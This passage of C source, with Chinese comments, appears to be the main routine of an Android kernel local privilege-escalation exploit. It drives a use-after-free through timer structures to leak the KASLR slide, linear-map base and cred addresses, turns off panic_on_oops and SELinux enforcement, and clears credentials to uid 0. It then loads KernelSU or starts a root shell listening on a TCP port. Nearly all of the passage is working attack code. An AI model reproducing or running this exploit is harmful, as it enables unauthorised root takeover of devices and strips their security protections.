    LOG_INFO("[profile] target = %s", TARGET_RELEASE);
}

static void ensure_log_dir(void)
{
    /* 日志目录默认 /data/local/tmp/98260-logs；万一被同名文件/符号链接占了，
     * 就依次试 .1~.9，都不行保持默认（open 会失败但不影响利用链）。
     * 只接受真正的目录（lstat + S_ISDIR），不跟随符号链接——/data/local/tmp
     * 是 0777 可写目录，不能让日志写进别人预设的链接里。
     * 目录给 0777 是为了残血 root（无 cap）的子进程也能写 netshell/ksud 日志。 */
    char cand[256];
    struct stat st;
    int picked = 0;

    snprintf(cand, sizeof(cand), "%s", LOG_DIR_DEFAULT);
    for (int i = 0; i <= 9 && !picked; i++) {
        if (i > 0)
            snprintf(cand, sizeof(cand), "%s.%d", LOG_DIR_DEFAULT, i);
        if (lstat(cand, &st) == 0) {
            if (S_ISDIR(st.st_mode)) {
                picked = 1;
            } else {
                /* 同名但不是目录：跳过，换下一个后缀 */
                continue;
            }
        } else if (mkdir(cand, 0777) == 0) {
            picked = 1;
        } else if (errno == EEXIST) {
            continue;   /* 竞态下被别人建了，下一轮再 stat 判定 */
        } else {
            break;      /* ENOENT/EROFS 等，再试也没用 */
        }
    }
    if (picked) {
        snprintf(g_log_dir, sizeof(g_log_dir), "%s", cand);
        (void)chmod(g_log_dir, 0777);
    }
    log_path(g_keeper_log, sizeof(g_keeper_log), "98260-run.log");
    log_path(g_pin_pid_file, sizeof(g_pin_pid_file), "98260-pin.pid");
}

int main(int argc, char **argv)
{
    ensure_log_dir();
    int have_slide = 0, have_lmap = 0;
    int check_target = 0;

    /* stdout 重定向到日志文件时默认 4KB 全缓冲，改行缓冲让进度实时可见。 */
    setvbuf(stdout, NULL, _IOLBF, 0);
    /* 本进程 setsid 后仍握着启动时的 fd 1/2（通常是 adb 的 pty）。
     * 调用方断开（切走 Termux、adb 服务被杀）时这条通道会失效：
     *   - pty：写返回 EIO，不产生信号，日志静默丢失
     *   - pipe/socket：写触发 SIGPIPE，默认动作是终止进程
     * 后者是致命的——进程一死，未 reap 的僵尸立刻过继给 init，
     * 内核随即遍历悬垂定时器树。所以 SIGPIPE 必须在最早期就忽略，
     * 让所有 dprintf 失败退化为"日志丢了但流程继续"。 */
    signal(SIGPIPE, SIG_IGN);
    /* 守墓分支：exec_fn 完成 execve 后必须常驻，不能退出。
     *
     * execve 内部的 exit_itimers() -> posix_cpu_timer_del() 已经用写原语
     * 把本 task 的 signal->posix_cputimers.bases[].timerqueue.rb_root 改成了
     * &task->cred（写 0 路径）或页内假节点（伪造 cred 路径）。该 task 一旦
     * 退出，release_task -> __exit_signal -> posix_cpu_timers_exit[_group]
     * 会顺着脏指针遍历，必 oops 并因 PANIC_ON_OOPS 直接 panic。
     *
     * 反过来，只要它不退出，group_dead 永不成立，这条清理路径就永远不执行。
     * 用 SIGSTOP 停住还顺带让它完全不被调度，tick 里的 fastpath_timer_check
     * 也碰不到这棵脏树。 */
    for (int i = 1; i < argc; i++)
        if (!strcmp(argv[i], "--exec-hold")) {
            set_comm("hold");
            for (;;)
                raise(SIGSTOP);
        }
    /* 快退分支：exec_fn 会 execve("/proc/self/exe", {prog,"--exec-ok"})。
     * 扫全部 argv 而非只看 argv[1]，避免 --exec-ok 出现在其它位置时被
     * 当成未知参数。子进程必须立刻退出，否则会重跑整条利用链、毁掉
     * UAF 竞态窗口。
     * 名字在这里补一下：execve 会把 comm 重置成可执行文件名（"exe"），
     * 而这个进程马上变成僵尸，ps 里就是靠 comm 认它。 */
    for (int i = 1; i < argc; i++)
        if (!strcmp(argv[i], "--exec-ok")) {
            set_comm("exec");
            _exit(0);
        }
    /* 内部 root shell 模式：由 cred_child(uid=0) fork 的子进程 exec 自身拉起
     * （老路径是 rootd 经 rootd_exec，socket bind 常失败已弃用）。它跳过整条
     * 利用链，只做 TCP 监听 + fork sh。必须在 TTY/画像初始化之前拦截。 */
    for (int i = 1; i < argc; i++)
        if (!strcmp(argv[i], "--root-shell")) {
            for (int j = 1; j < argc; j++)
                if (!strcmp(argv[j], "--netshell-port") && j + 1 < argc)
                    g_netshell_port = atoi(argv[++j]);
            set_comm("netsh");
            setvbuf(stdout, NULL, _IOLBF, 0);
            _exit(stage_g_netshell());
        }
    /* 到这里才是真正跑利用链的进程：先把 argv[0] 撑长（一次 exec，此时
     * 身上没有任何 timer / 僵尸 / 假 cred，绝对安全），再记下 argv 区，
     * 后面每 fork 一个角色都能把 cmdline 一起改掉。 */
    reexec_prefixed(argc, argv);
    proc_title_init(argc, argv);
    /* 记录自身绝对路径：rootd 用它经 sh -c 反拉 --root-shell。必须在 exec
     * 之前读 /proc/self/exe（此时还没 setsid/改 cwd）。 */
    {
        ssize_t n = readlink("/proc/self/exe", g_self_path, sizeof(g_self_path) - 1);
        if (n > 0) g_self_path[n] = 0;
    }
    color_init();       /* 按 env/TTY 定颜色，让参数解析期的错误也能带色 */

    P = TARGET_PROFILE;   /* 编译进来的那份（devices/<release>/target.h） */
    {
        const char *ppath = "/data/local/tmp/98260/profile.conf";
        struct profile loaded;
        if (access(ppath, R_OK) == 0) {
            int lr = profile_load_hocon_file(ppath, &loaded);
            if (lr == 0) {
                P = loaded;
                g_profile_loaded = 1;
                LOG_INFO("[profile] 已自动加载运行时画像 %s（release=%s）",
                         ppath, P.release);
            } else {
                LOG_ERR("[profile] 运行时画像 %s 无效(rc=%d)，拒绝回退到不匹配的编译表",
                        ppath, lr);
                return 1;
            }
        }
    }

    /* 日志等级默认 0：主流程之外一律不吭声。环境变量只给初值，命令行
     * -v/-vv/-vvv 优先覆盖它。 */
    {
        const char *e = getenv("C98260_VERBOSE");
        if (e) {
            int n = atoi(e);
            if (n > 0) g_verbose = n > 3 ? 3 : n;
        }
    }

    for (int i = 1; i < argc; i++) {
        const char *a = argv[i];
        if (!strcmp(a, "-h") || !strcmp(a, "--help") ||
            !strcmp(a, "help") || !strcmp(a, "-?")) {
            print_flow(!strncmp(argv[0], EXP_NAME_PREFIX, strlen(EXP_NAME_PREFIX))
                       ? "./98260" : argv[0]); return 0;
        } else if (a[0] == '-' && a[1] == 'v' &&
                   strspn(a + 1, "v") == strlen(a + 1)) {
            /* -v / -vv / -vvv：等级就是 v 的个数，封顶 3。 */
            g_verbose = (int)strlen(a + 1);
            if (g_verbose > 3) g_verbose = 3;
        } else if (!strncmp(a, "--verbose=", 10)) {
            int n = atoi(a + 10);
            g_verbose = n <= 0 ? 0 : (n > 3 ? 3 : n);
        } else if (!strcmp(a, "--slide") && i + 1 < argc) {
            g_slide = strtoull(argv[++i], NULL, 0); have_slide = 1;
            /* 显式给了窗口外的值：信任用户，只校验 2MiB 对齐。 */
            if ((g_slide & (GK_SZ_2M - 1)) ||
                g_slide < GK_SLIDE_MIN || g_slide > GK_SLIDE_MAX)
                g_slide_user = 1;
        } else if (!strcmp(a, "--check-target")) {
            check_target = 1;
        } else if (!strcmp(a, "--page-offset") && i + 1 < argc) {
            P.page_offset = strtoull(argv[++i], NULL, 0); have_lmap = 1;
        } else if (!strcmp(a, "--kaslr-only"))     g_kaslr_only = 1;
        else if (!strcmp(a, "--lmap-only"))        g_lmap_only = 1;
        else if (!strcmp(a, "--cred-only"))        g_cred_only = 1;
        else if (!strcmp(a, "--poke") && i + 1 < argc) {
            if (poke_add(strtoull(argv[++i], NULL, 0), POKE_ABS, "自定义绝对地址")) {
                elog("--poke 最多 %d 个", MAX_POKES); return 1;
            }
        } else if (!strcmp(a, "--poke-link") && i + 1 < argc) {
            if (poke_add(strtoull(argv[++i], NULL, 0), POKE_LINK, "自定义链接地址")) {
                elog("--poke 最多 %d 个", MAX_POKES); return 1;
            }
        } else if (!strcmp(a, "--poke-retry") && i + 1 < argc) {
            g_poke_retry = atoi(argv[++i]);
            if (g_poke_retry < 1)  g_poke_retry = 1;
            if (g_poke_retry > 20) g_poke_retry = 20;
        }
        else if (!strcmp(a, "--selinux-only"))     g_selinux_only = 1;
        else if (!strcmp(a, "--force-e3")) g_force_e3 = 1;
        else if (!strcmp(a, "--low-cap"))  g_cap_mask = LOWCAP;
        else if (!strcmp(a, "--full-cap")) g_cap_mask = FULLCAP;
        else if (!strcmp(a, "--force-release")) g_force_release = 1;
        else if (!strcmp(a, "--netshell-port") && i + 1 < argc)
            g_netshell_port = atoi(argv[++i]);
        else if (!strcmp(a, "--set-kernelsu") && i + 1 < argc)
            snprintf(g_set_kernelsu, sizeof(g_set_kernelsu), "%s", argv[++i]);
        else {
            /* 关键修正：未知参数绝不能静默忽略。早期版本 -h 就是被这样吞掉，
             * 结果直接把整条利用链跑起来了。现在一律报错 + 打印用法退出。 */
            elog("未知参数：%s", a);
            fprintf(stderr, "\n");
            print_flow(argv[0]);
            return 1;
        }
    }
    if (getenv("C98260_SELINUX_ONLY")) g_selinux_only = 1;
    if (getenv("C98260_CRED_ONLY")) g_cred_only = 1;
    if (getenv("PLANT_FAST")) g_fast = 1;

    /* 主进程（keeper 模式下的 launcher）先立名字：fork 出去的 keeper /
     * worker / cred_child 都继承它，再各自改成自己的角色名。 */
    set_proc_name("98260");

    /* 定位 KernelSU 管理器里的 ksud（pm path + stat，不需 root），放在提权
     * 之前；复制到 /data/adb/ksud 与启动在提权后由 cred_child 完成。
     * 单步模式（只泄露 / poke / 仅关 SELinux 等）不需要。 */
    {
        int single = g_kaslr_only || g_lmap_only || g_cred_only
                  || g_selinux_only || g_npoke || check_target;
        if (!single) ksud_locate();
    }

    LOG_V1("[kaslr] VA_BITS=%d（target.h 固定）公式窗口=[%#" PRIx64
           ", %#" PRIx64 "]",
           TARGET_VA_BITS, (uint64_t)GK_SLIDE_MIN, (uint64_t)GK_SLIDE_MAX);

    /* 两个仅泄露模式互斥；「实际泄露」不能与「直接给值」并用。
     * --lmap-only 允许配 --slide：校准 B 要用 timer_link+slide 过滤
     * call_site，先给 slide 就能省掉一轮校准 A。排在画像自动选择之前，
     * 让参数错误成为第一条输出。 */
    if (g_kaslr_only && g_lmap_only) {
        elog("--kaslr-only 与 --lmap-only 只能选一个"); return 1;
    }
    /* 三个 only 都是「单步即退出」，同时给两个会让退出点互相盖掉，
     * 输出的 marker 也就无法判断到底走了哪条。 */
    if (g_cred_only && (g_kaslr_only || g_lmap_only)) {
        elog("--cred-only 不能与 --kaslr-only / --lmap-only 并用"); return 1;
    }
    if (g_cred_only && g_selinux_only) {
        elog("--cred-only 与 --selinux-only 只能选一个"); return 1;
    }
    /* cred 的 call_site 匹配要用 slide（cred_link + slide），所以允许
     * --slide 跳过校准 A；给了就省一轮 timer 风暴。 */
    if (g_kaslr_only && have_slide) {
        elog("--kaslr-only 用于实际泄露 slide，不能与 --slide 并用");
        return 1;
    }
    if (g_lmap_only && have_lmap) {
        elog("--lmap-only 用于实际泄露 page_offset，"
             "不能与 --page-offset 并用");
        return 1;
    }
    /* poke 是独立终点（写完即退），与其它单步模式互斥 */
    if (g_npoke && (g_kaslr_only || g_lmap_only || g_cred_only || g_selinux_only)) {
        elog("--poke/--poke-link 不能与 "
             "--kaslr-only/--lmap-only/--cred-only/--selinux-only 并用");
        return 1;
    }

    /* 协议行：日志里能直接看到这份二进制是哪张表编出来的。 */
    marker("C98260_TARGET=%s", TARGET_RELEASE);
    LOG_INFO("[cap] 落袋掩码=%#" PRIx64 "（%s）",
             (unsigned long long)g_cap_mask,
             g_cap_mask == LOWCAP ? "low-cap" : "full-cap");
    if (g_verbose)
        LOG_OK("[verbose] 日志等级 %d（-v/-vv/-vvv 或 C98260_VERBOSE=N 控制）",
               g_verbose);
    /* 偏移表在编译期定死（devices/<release>/target.h）；表与内核对不上
     * 就不许往下走，写错 .data 地址比写失败危险得多。 */
    if (!g_force_release && profile_check_release() != 0)
        return 1;

    /* 不触发 UAF 的自检：只算 target 并判断是否非负且 2MiB 对齐。
     * 用于把「校准 A 解出荒谬 slide」这类隐患在真机注入前挡下来。 */
    if (check_target) {
        uint64_t sel = slide_addr(P.selinux_link) - 7;
        int ok = selinux_target_ok(sel);
        LOG_CFG("[check] selinux_link=%#" PRIx64 " slide=%#" PRIx64
                " target=%#" PRIx64 " 公式窗口=[%#" PRIx64 ", %#" PRIx64 "]",
                P.selinux_link, g_slide, sel,
                (uint64_t)GK_SLIDE_MIN, (uint64_t)GK_SLIDE_MAX);
        if (ok) LOG_OK("[check] 目标地址在合理范围内");
        else    LOG_WARN("[check] 目标地址越界：拒绝注入，请核对 target.h/slide");
        return ok ? 0 : 9;
    }

    timing_start();   /* 从此刻计全程；帮助 / 画像转储 / 参数错误不计时 */

    log_sync();
    verbose_env_probe();
    dump_profile();
    /* 仅泄露模式不碰 SELinux 前置检查，避免日志里出现无关的 errno=13。 */
    if (!g_kaslr_only && !g_lmap_only && !g_cred_only)
        (void)read_enforce_is_permissive();

    ipc = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
               MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (ipc == MAP_FAILED) return finish(1);
    memset(ipc, 0, sizeof(*ipc));
    if (pin_cpu(0)) return finish(1);
    set_buffer_kb(16384);   /* 回读真实值，后面的 timer 数量按它裁剪 */

    /* [1] 校准 A：--slide 直接给值时标 skipped，避免误以为真的泄露过一次 */
    if (have_slide) {
        g_slide_known = 1;
        emit_status("calib_a", "skipped");
        stage_skipped("校准 A (KASLR slide)");
    } else {
        emit_status("calib_a", "running");
        stage_begin();
        if (stage_a_calibrate_slide()) {
            emit_status("calib_a", "failed");
            stage_done("校准 A (KASLR slide)", "失败");
            elog("[calib_a] 失败：无法解出 KASLR slide");
            if (!g_cred_only) {
                disarm_all();
                return finish(2);
            }
            /* cred-only 例外：cred_link 匹配不到就退回按 cred_size 弱匹配，
             * 不需要 slide。弱匹配会被同尺寸 slab 带偏，结果只作调试参考。 */
            LOG_WARN("[cred] 没有 slide，改按 cred_size=%u 弱匹配；"
                     "同尺寸分配较多时结果可能不是 cred", P.cred_size);
            disarm_all();
        } else {
            g_slide_known = 1;
            emit_status("calib_a", "ok");
            stage_done("校准 A (KASLR slide)", NULL);
        }
    }
    if (g_slide) LOG_LEAK("[slide] %#" PRIx64, g_slide);
    else         LOG_WARN("[slide] 0（校准 A 未成功，后续按无 slide 处理）");

    /* ---- only #1：仅泄露 KASLR slide -------------------------------------
     * stage_a 已在人读日志里给出 slide 并自行 disarm_kmem_cache_alloc()。
     * 这里到此为止：不跑校准 B、不 setsid、不 leak_task / UAF / 提权 /
     * netshell，也不 fork 任何常驻进程，退出后不留痕。 */
    if (g_kaslr_only) {
        disarm_all();
        LOG_LEAK("[leak] 仅泄露 KASLR slide：%#" PRIx64, g_slide);
        LOG_LEAK("[leak] 本次启动 _text ≈ %#" PRIx64,
                 UINT64_C(0xffffffc008000000) + g_slide);
        LOG_OK("[leak] 完整利用时可用：--slide %#" PRIx64, g_slide);
        return finish(0);
    }

    /* ---- only #3：仅探测 cred 分配地址 -----------------------------------
     * 与 --kaslr-only 同一层：只要 A 的 slide 去匹配 call_site
     * （needle = cred_link + slide），拿到本次启动里一次 prepare_creds()
     * 分配的 struct cred 内核虚拟地址就退出。不跑 B、不 setsid、不
     * leak_task、不 UAF、不碰 SELinux，退出前杀掉 capset 触发子进程。
     *
     * 语义边界：拿到的是 cred_child 执行 capset 时 prepare_creds() 分配的
     * 那一块，capset 返回 0 表示 commit_creds() 已把它装成 cred_child 的
     * current->cred。主进程的 cred 不在这里，要另靠 E3 伪造。 */
    if (g_cred_only) {
        uint64_t cred = 0;
        int rc = -1;
        disarm_all();
        emit_status("cred", "running");
        stage_begin();
        if (cred_child_ensure()) {
            emit_status("cred", "failed");
            elog("[cred] 无法建立 capset 触发子进程");
            return finish(4);
        }
        /* capset 的分配记录偶尔撞上环被覆盖或事件刚启用，重试几轮成本很低 */
        for (int i = 0; i < 3 && rc; i++) {
            if (i) {
                struct timespec nap = { .tv_sec = 0, .tv_nsec = 200000000L };
                nanosleep(&nap, NULL);
            }
            rc = leak_cred_addr(&cred);
            if (rc) LOG_WARN("[cred] 第 %d 轮未取到样本，重试", i + 1);
        }
        disarm_all();
        cred_child_reap();
        if (rc) {
            emit_status("cred", "failed");
            stage_done("cred 地址探测", "失败");
            elog("[cred] 三轮都没取到可用样本：先确认 tracefs 可写，"
                 "再核对画像的 cred_link / cred_size");
            return finish(4);
        }
        emit_status("cred", "ok");
        stage_done("cred 地址探测", NULL);
        LOG_LEAK("[cred] 分配地址=%#" PRIx64, cred);
        LOG_DIM("[cred] capset 已返回并把这块 cred 装了上去了，它就是 cred_child 的 current->cred");
        /* slab 只会落在 linear map 里。落在外面的几乎一定是 by_size 弱匹配
         * 抓到的同尺寸对象（176/184 字节的 slab 不止 cred 一家）。 */
        if (P.page_offset &&
            (cred < P.page_offset || cred - P.page_offset >= (UINT64_C(1) << 38)))
            LOG_WARN("[cred] %#" PRIx64 " 不在 linear map [%#" PRIx64
                     ", +256G) 内，很可能是弱匹配的假阳性，不要当真实 cred 用",
                     cred, P.page_offset);
        return finish(0);
    }

    /* [2] 校准 B（失败只降级，用画像默认值，不中止） */
    int b_rc = 0;
    if (have_lmap) {
        emit_status("calib_b", "skipped");
        stage_skipped("校准 B (page_offset)");
        log_page_offset_hint(have_lmap ? "命令行 --page-offset" : "表默认");
    } else {
        emit_status("calib_b", "running");
        stage_begin();
        b_rc = stage_b_calibrate_lmap();
        emit_status("calib_b", b_rc ? "degraded" : "ok");
        stage_done("校准 B (page_offset)", b_rc ? "未命中，降级" : NULL);
    }

    /* ---- only #2：仅泄露 page_offset（线性映射基址）---------------------
     * stage_b 已在人读日志里给出 page_offset 并自行 disarm_all()。
     * 注意 B 依赖 A 的 slide（site_link = timer_link + g_slide），所以本模式
     * 会先跑 A；若命令行已给 --slide 则跳过 A 直接跑 B。 */
    if (g_lmap_only) {
        disarm_all();
        if (b_rc)
            LOG_WARN("[leak] page_offset=%#" PRIx64 "（校准 B 未命中，"
                     "退回画像默认值，非实测，勿用于完整利用）", P.page_offset);
        else
            LOG_LEAK("[leak] page_offset=%#" PRIx64 "（实测）", P.page_offset);
        /* 只有实测命中才给可复制的命令行片段，避免把兜底默认值当结果 */
        if (!b_rc)
            LOG_OK("[leak] 完整利用时可用：--slide %#" PRIx64
                   " --page-offset %#" PRIx64, g_slide, P.page_offset);
        return finish(b_rc ? 3 : 0);  /* 无基址命中时只退回画像默认值，不算成功 */
    }

    /* ---- 写零直通车：--poke ---------------------------------------------
     * 到这里 slide / page_offset 都已就位（实测或命令行给），只差写。
     * 不 setsid、不 leak_task、不碰 SELinux、不提权；写完就退。
     * 守墓进程留在 T 态被 init 收养——树已脏，收尸必 oops。 */
    if (g_npoke) {
        disarm_all();
        emit_status("poke", "running");
        stage_begin();
        int prc = run_pokes();
        stage_done("poke 写零", prc ? "有地址未命中" : NULL);
        emit_status("poke", prc ? "failed" : "ok");
        return finish(prc ? 6 : 0);
    }

    /* 托管模式始终开启：把僵尸的所有权交给一个只 pause 的 subreaper，本进程
     * 收尾后就能正常退出。必须在下面的 setsid 之前建好三层结构。 */
    {
        int kr = spawn_keeper();
        if (kr < 0)
            LOG_WARN("[keeper] 未启用（fork/prctl 失败），按普通模式继续："
                     "本进程退出后仍需重启设备");
    }

    /* 脱离父会话：调用方退出时本进程与 rootd 要继续活着 */
    (void)setsid();
    emit_status("inject", "running");

    /* [2.5] 先关 panic_on_oops：一次写原语直接清 .data，不依赖 root、
     * 不依赖 SELinux。放在 stage_c 之前，后续 UAF 即使 oops 也只杀当前
     * task，不会整机 panic 丢现场。 */
    stage_begin();
    defuse_panic();
    stage_done("关 panic_on_oops", g_panic_defused ? NULL : "写原语未命中");

    /* [3] 泄漏 task_struct；selinux-only 模式不需要它，也不留常驻进程 */
    if (!g_selinux_only) {
        stage_begin();
        if (stage_c_leak_task()) {
            LOG_ERR("[task] 地址泄漏失败");
            stage_done("leak_task (地址泄漏/钉页)", "失败");
            disarm_all(); emit_status("inject", "failed"); return finish(5);
        }
        stage_done("leak_task (地址泄漏/钉页)", NULL);
    } else {
        stage_skipped("leak_task (地址泄漏/钉页)");
    }

    /* [4..7] 关闭 SELinux -> 写0 提权 */
    {
        stage_begin();
        int rc = stage_d_disable_selinux();
        if (rc == -2) {          /* 写前闸判定地址不可信：继续只会写坏内核 */
            stage_done("UAF 注入 + 关闭 SELinux", "目标地址越界，中止");
            emit_status("inject", "failed");
            return finish(9);
        }
        if (g_selinux_only) {
            stage_done("UAF 注入 + 关闭 SELinux", rc ? "失败" : NULL);
            emit_status("inject", rc == 0 ? "ok" : "failed");
            return finish(rc == 0 ? 0 : 7);
        }
        /* rc==1 是「12 轮都没确认到 Permissive」，不是失败也不是成功。
         * 以前这里直接 stage_done(NULL) 当成功继续，读者看不出区别；
         * 而 enforcing 下 E3 的 capget/capset 会被 selinux_capget/capset
         * 拒成 EACCES（blob sid=1 只保证 sid 在 sidtab 里，不保证策略允许
         * kernel 域对自己做 getcap/setcap），很容易误判成「页坏了」。
         * 现在 stage_e 会再复核一次，仍不是 Permissive 就跳过 E3。 */
        if (rc == 1 && !g_force_e3)
            LOG_WARN("[selinux] 未确认 Permissive（12 轮写原语都没换来回读成功）："
                     "stage_e 会复核，仍不是 Permissive 就跳过 E3，"
                     "只保留残血 DAC root（uid=0，无 cap）");
        stage_done("UAF 注入 + 关闭 SELinux", rc ? "未确认，继续" : NULL);
    }

    /* stage_d 之后 SELinux 才是 Permissive（或本来已关闭），此时再建
     * io_uring ring：shell 域在 Enforcing 下 io_uring_setup 返回 EACCES，
     * 之前放在 stage_c 里必然失败并回退到会 panic 的 skb 假 cred 页。
     * 建好后立即 fork 一个只 pause 的 holder 继承 fd 与映射，确保即使
     * worker 退出、有人误杀或 lmkd 清理，ring 页也不会回 buddy。 */
    if (!g_uring_ready && read_enforce_is_permissive()) {
        stage_begin();
        if (io_uring_prepare_cred() == 0) {
            pid_t hp = spawn_uring_holder();
            if (hp < 0) {
                LOG_WARN("[uring] holder fork 失败 errno=%d：ring fd 仅由主进程持有",
                         errno);
            } else {
                STAGE_LOG("[uring] 常驻 holder pid=%d 已钉住 ring fd 与映射",
                          (int)hp);
            }
            stage_done("io_uring 假 cred 页", NULL);
        } else {
            g_uring_blocked = 1;
            stage_done("io_uring 假 cred 页", "失败");
            LOG_ERR("[uring] SELinux 已 Permissive 但 io_uring_setup 仍失败；"
                    "禁止回退旧 skb 假 cred 页（该路径会触发 put_cred_rcu / "
                    "mod_sysfs_setup panic）");
        }
    } else if (!g_uring_ready) {
        STAGE_LOG("[uring] SELinux 未确认 Permissive，跳过 io_uring 假 cred 页");
    }
    stage_begin();
    /*
     * 必须检查返回值。之前的写法丢掉了它：cred 12 轮全失败后照样
     * 报成功、起 nc，最后实际仍是 uid=2000(shell)，把失败伪装成成功。
     * 现在走的是写 0 路径（parent == NULL），失败退出不会再引 panic，
     * 所以直接收工，不必像伪造 cred 那样 pause() 钉页。
     */
    int cred_rc = stage_e_escalate_cred();
    if (cred_rc == 2) {
        /* 不是失败：E1 已经把 cred_child 的 uid 清成 0（真 cred，fork/exec
         * 安全），只是没有 cap。E3 被 SELinux 门控拦下，故意不进。 */
        stage_done("伪造 cred 提权", "跳过（SELinux 未关）");
        emit_status("inject", "skipped");
        LOG_WARN("[inject] E3 已按门控跳过：当前是残血 DAC root（uid=0，无 cap），"
                 "netshell 会以该身份起 —— mount/setuid/写 sysctl 会 EACCES。"
                 "要拿 CAP_SYS_MODULE 必须先让 SELinux 进 Permissive，或加 --force-e3");
        log_sync();
    } else if (cred_rc) {
        stage_done("伪造 cred 提权", "失败");
        emit_status("inject", "failed");
        LOG_WARN("[inject] uid 未清零，提权失败，跳过 rootd/nc");
        log_sync();
        return finish(8);
    } else {
        stage_done("伪造 cred 提权", NULL);
        emit_status("inject", "ok");
    }

    /* 最后一次确认 panic_timeout：E2 那次是 cred_child 代写的，如果当时
     * 没成功，这里主进程已经是满 cap root，再补一次。
     * 它和 panic_on_oops 是两件事：前者管「真 panic 了会不会自己起来」，
     * 后者管「oops 会不会升级成 panic」。 */
    if (g_panic_timeout > 0 && !g_panic_timeout_ok) {
        if (cred_rc == 2) {
            /* 主进程 uid=2000，写 /proc/sys/kernel/panic 只会 EACCES；
             * E2 已经让 cred_child 代写过一次，没成就是没成。 */
            LOG_WARN("[panic] panic_timeout 仍未生效（目标 %d 秒）：残血模式下"
                     "主进程无 cap，写不进去；真 panic 后需长按电源", g_panic_timeout);
        } else {
            LOG_WARN("[panic] panic_timeout 尚未确认（目标 %d 秒）：真 panic 后"
                     "设备会停住，只能长按电源", g_panic_timeout);
            (void)panic_timeout_apply("收尾补写");
        }
    }

    /* [8] 提权后：给出 root 通道，开放 nc。
     * 不做 su -c id 之类的校验：本版本未加载 su，root 身份由 stage_e
     * 里 ask_child 回报的 uid=0/euid=0 确认，nc 由 uid=0 子进程直起。 */

    /* cred_child 若还指向伪造页，任何 fork/exec 都会把它推到 usage=0 触发
     * __put_cred，把一块 skb 页当成 cred slab 还回去。这种状态宁可什么都不
     * 拉，也不能把一颗延时炸弹塞进内核。 */
    if (g_fake_cred) {
        LOG_WARN("[终端] cred_child 的 cred 仍指向伪造页（落袋失败），"
                 "不拉起 netshell —— 此时 fork+exec 会 free 一块 skb 页。"
                 "设备当前可用，但重启前不要再跑第二次");
        /* 这里绝不能走到 [9] 的 close_stream() + finish()。
         *
         * g_pin 里那几对 fd 是这块页唯一的持有者。主进程一 return，
         * fd 全被内核关掉 -> skb 释放 -> put_page -> 页回 buddy；
         * 而 cred_child 的 current->cred 还指着它。留在 skb 里至少
         * 是「我们自己写的、内容已知的页」，进 buddy 之后就是任何人都
         * 能拿到、随时会被改写的空闲页 —— 比 SIGKILL 更脏。
         *
         * 所以原地停住：屏掉能杀掉本进程的信号，pause 到设备重启。
         * cred_child 此时还阻塞在 read(g_wake) 上，不占 CPU；它也不能
         * 退出（一退就 put_cred(usage=0) -> 0-1 != 0，虽然没有立即 free，
         * 但 fork/exec 都会把 usage 推过 0 再回落，最终 still free）。 */
        signal(SIGINT, SIG_IGN);
        signal(SIGTERM, SIG_IGN);
        signal(SIGHUP, SIG_IGN);
        LOG_WARN("[常驻] 本进程停在原地守着这块页（Ctrl+C 不响应）："
                 "退出会让 cred_child 的 cred 悬垂。要清理只能重启设备");
        log_sync();
        for (;;) pause();
    } else {
        /* 主路径：cred_child(uid=0, shell 域) 把定位到的 >5MB so 复制到
         * /data/adb/ksud（0755）并执行 `ksud late-load --package-name <pkg>`。
         * 校验标准：shell 域跑 lsmod，输出里出现独立 token "kernelsu" 就算成功；
         * 只有 late-load 失败（没定位到 ksud / 下发失败 / 10s 内 lsmod 没看到
         * kernelsu）才拉起 netshell 作为备用 root shell 路径。 */
        int ksu_ok = 0;
        if (g_ksud_found) {
            int krc = run_ksud_via_child();
            if (krc == 0) {
                LOG_OK("[ksud] 已下发启动（%s），ksud 日志见 logcat -s KernelSU",
                       g_ksud_pkg);
                ksu_ok = wait_kernelsu_module(10000);
                if (ksu_ok)
                    LOG_OK("[ksud] KernelSU 启动成功：shell 域 lsmod 命中 kernelsu 模块");
                else
                    LOG_WARN("[ksud] late-load 判定失败：10s 内 shell 域 lsmod "
                             "未出现 kernelsu 模块");
            } else {
                LOG_WARN("[ksud] 下发失败 rc=%d", krc);
            }
        } else {
            LOG_WARN("[ksud] 未定位到可用的 ksud：late-load 不可用");
        }

        if (ksu_ok) {
            LOG_OK("[终端] KernelSU 已接管，不拉起 netshell 备用终端");
        } else {
            LOG_WARN("[终端] late-load 未成功，拉起 netshell 作为备用 root shell 路径");
            /* netshell 必须由 uid=0 进程拉起，nc 连上才是 root shell。
             * 主通道：复用已验证通道 —— cred_child(uid=0) fork 子进程 exec 自身
             * --root-shell，绕开 rootd 那个在部分机型 bind 失败的 AF_UNIX socket。
             * 回退：新通道不可用时再试 rootd_exec。
             *
             * 结论必须等这里跑完再打。旧代码在调用之前就无条件印「网络终端已
             * 开放」，于是 spawn 失败时日志照样说「已开放」，把人引到错误的
             * 方向去查 nc/端口。 */
            {
                int nrc = spawn_netshell_via_child();
                if (nrc < 0) {
                    char rcmd[768];
                    LOG_WARN("[终端] exec 通道拉 netshell 失败(rc=%d)，回退 rootd", nrc);
                    snprintf(rcmd, sizeof(rcmd), "%s --root-shell --netshell-port %d",
                             g_self_path, g_netshell_port);
                    nrc = rootd_exec(rcmd, 0);        /* fire-and-forget，长驻监听 */
                }
                if (nrc >= 0 && g_caps_ok)
                    LOG_OK("[终端] 网络终端已拉起｜端口 %d | nc 127.0.0.1 %d",
                           g_netshell_port, g_netshell_port);
                else if (nrc >= 0)
                    LOG_WARN("[终端] 网络终端已拉起｜端口 %d，但只有 uid=0 的 DAC root"
                             "（无 cap）：能读写大部分路径，setuid/挂载/改 sysctl 会失败",
                             g_netshell_port);
                else
                    LOG_WARN("[终端] 网络终端未能拉起（端口 %d，rc=%d）：exec 与 rootd "
                             "两条通道都失败",
                             g_netshell_port, nrc);
            }
        }
    }

    /* [9] 退场：让 cred_child 转成静默守护后主进程立即正常退出。
     * 旧设计是死循环 waitpid(cred_child)，但 cred_child 永不主动退出，导致
     * 主进程卡住必须 Ctrl+C。现在 netshell/exec 都已从 cred_child fork 成
     * 独立进程（setsid + 自己重定向 stdio），主进程无需再陪着。
     *
     * 关键：不能让 cred_child 带着仍打开的 g_wake 读端被遗留——主进程退出
     * 会关闭写端，cred_child 的 read() 拿到 EOF 后会 `continue` 空转吃满 CPU。
     * 所以先发 0xAA 让它 setsid + 关 stdio + pause() 永久睡眠，安静钉住页面。
     * 绝不 SIGKILL 它：它还引用着当前 cred，强杀会让内核踩空 panic。 */
    {
        unsigned char daemon_cmd = 0xAA;
        char ack[32];
        struct pollfd pfd;
        /* 先清掉回执管道里 netshell 残留的应答 */
        if (g_report[0] >= 0) {
